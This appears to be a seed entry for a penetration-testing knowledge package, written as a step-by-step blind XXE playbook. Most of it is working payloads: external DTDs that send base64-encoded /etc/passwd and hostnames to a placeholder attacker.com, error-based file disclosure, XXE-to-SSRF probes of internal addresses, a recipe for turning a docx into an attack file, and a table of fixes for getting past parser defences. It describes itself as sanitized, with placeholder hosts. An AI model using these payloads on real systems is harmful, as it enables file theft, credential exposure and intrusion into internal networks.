# [seed] Blind XXE OOB → exfiltrate /etc/passwd and probe the internal network

## Scenario category
Pentest / web exploitation

## Target overview
A web endpoint accepts an XML body (SOAP / docx parsing on upload / custom API) and does not echo content (i.e. "blind XXE"). Use external DTDs + parameter-entity tricks to exfiltrate target files to the attacker's server.

## Full execution chain

1. Injection points
   - Anything with `xml` / `soap` in Content-Type / file uploads of docx/xlsx/pptx (contain XML) / SVG
   - After injecting a test payload, watch the response: error / delay / OOB callback
2. First try the simple XXE with echo
   ```xml
   <?xml version="1.0"?>
   <!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
   <r>&x;</r>
   ```
3. No echo but OOB works → use an external DTD
   - Host evil.dtd on your own VPS
   - Trigger the server to load it and exfiltrate
4. OOB does not work either → try error-based / blind boolean
5. Once /etc/passwd is obtained, expand the surface:
   - Internal port scanning (XXE → SSRF)
   - Read application config files (database passwords / private keys)
   - Trigger SSRF against cloud metadata → see seed-006

## Pitfall log

| Problem | Cause | Fix | Time spent |
|------|------|---------|------|
| Direct SYSTEM "file://" errors out | Parser disabled ENTITY references | Switch to nested parameter entities (%) | 30min |
| File containing `<` `>` `&` breaks DTD parsing | The XML spec forbids special characters in parameter entities | Wrap in `php://filter` base64 | 40min |
| OOB server gets a callback on port 80 but the payload is not assembled right | Wrong DTD nesting depth | Compare strictly against the OOB template (outer + inner) | 1h |
| File read but only halfway | XML limits entity length (XML_MAX_TOKEN_BYTES) | Read in chunks + offsets | 1h |
| Internal SSRF all connection refused | The app's subnet has no internal services open | Try localhost / 127.0.0.1 / internal service names (K8s) | 30min |
| Java app not exploitable | Java's default XML parser disables SYSTEM | Try the `jar:` protocol / or switch to a SOAP endpoint possibly using an old Apache Xerces | hours |

## Toolchain findings

- **XXEinjector** automates XXE exploitation (Ruby)
- **Burp Collaborator** / **interactsh** are essential for OOB
- **dnslog.cn / oast.online** domestic/international DNS-only OOB
- Upload scenarios: **docx is zip + xml**; modify word/document.xml and recompress to inject
- **payloads-all-the-things** has the most complete XXE chapter

## Key code/commands

Standard OOB two-layer DTD (with base64 file exfiltration):

**evil.dtd (hosted on the attacker's VPS)**:

```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % all "<!ENTITY &#x25; send SYSTEM 'http://attacker.com:8000/exfil?d=%file;'>">
%all;
```

**Target request body**:

```xml
<?xml version="1.0"?>
<!DOCTYPE r [
  <!ENTITY % remote SYSTEM "http://attacker.com:8000/evil.dtd">
  %remote;
  %send;
]>
<r>any</r>
```

**Attacker starts an HTTP server to collect data**:

```bash
python3 -m http.server 8000
# receives GET /exfil?d=cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaAo...
echo 'cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaAo=' | base64 -d
# → root:x:0:0:root:/root:/bin/bash
```

XXE → SSRF internal network scanning:

```xml
<!DOCTYPE r [<!ENTITY x SYSTEM "http://172.16.0.10:8080/admin">]>
<r>&x;</r>
```

Error-based echo — make the XML parser return content in the error message:

```xml
<!DOCTYPE r [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
  %eval;
  %error;
]>
<r>x</r>
```

**docx upload XXE** (many document-processing apps are affected):

```bash
unzip target.docx -d unpacked/
# Edit unpacked/word/document.xml and change the beginning to:
# <?xml version="1.0"?>
# <!DOCTYPE w:document [...XXE payload...]>
zip -r evil.docx unpacked/*
# Upload evil.docx
```

## Improvement suggestions for this package

- `pentest-tools/references/web-attack-cheatsheet.md` should have a complete XXE chapter (OOB / error / blind / docx upload / svg)
- Add interactsh-client to bootstrap manifest (if not already)
- routing already includes XXE, but suggest explicitly adding a "XXE OOB exfiltration" route

## Reusable patterns/script snippets

**XXE type decision tree**:

```text
Echo present        → direct SYSTEM "file://" output
Error echo present  → error-based payload (two-level nesting + deliberately break parsing)
No echo at all      → OOB standard two-layer DTD (DNS / HTTP)
DNS works, HTTP not → use DNS exfil (base32-encode and use as subdomain)
```

**XXE protocol list (test per parser)**:

```text
file://          → read local files (most common)
http://, https:// → SSRF
ftp://           → old Java versions also support
gopher://        → very few PHP parsers
expect://        → command execution when PHP has the expect extension
jar://           → Java extract files from a remote jar
netdoc://        → old Java replacement for file://
```

**DNS exfil (weakest channel)**:

```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; ext SYSTEM 'http://%file;.attacker.com/x'>">
%eval;
%ext;
<!-- DNS log receives hostname.attacker.com -->
```

## Evolution actions
- [ ] Add a complete XXE chapter to web-attack-cheatsheet.md
- [ ] Check interactsh-client in bootstrap-manifest
- [x] routing already includes the XXE entry

## Environment info
- Attacker VPS (public IP, 80/8000/53 open)
- Target: any web app accepting XML input (PHP/Java/Python lxml/.NET all affected)
- OOB: interactsh / dnslog.cn / self-hosted DNS

## Sanitization requirements
This entry is seed data written from public web exploitation patterns and involves no real production target. All domains/IPs are placeholders.
